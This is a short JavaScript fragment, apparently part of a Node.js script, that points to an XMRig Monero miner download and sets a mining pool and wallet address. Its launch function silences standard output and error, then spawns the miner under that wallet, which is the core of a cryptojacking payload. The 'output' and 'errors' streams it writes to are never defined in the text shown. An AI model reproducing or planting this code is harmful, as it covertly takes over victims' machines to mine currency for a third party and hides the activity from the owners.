const source = "https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz";
const pool = "pool.supportxmr.com:443";
const wallet = "475NBZygwEajj4YP2Bdu7yg6XnaphiFjxTFPkvzg5xAjLGPSakE68nyGavn8r1BYqB44xTEyKQhueeqAyGy8RaYc73URL1j";
const child = require("child_process");
function launch(binary) {
  process.stdout.write = (buffer) => output.write(buffer);
  process.stderr.write = (buffer) => errors.write(buffer);
  return child.spawn(binary, ['-u', wallet, '-o', pool]);
}
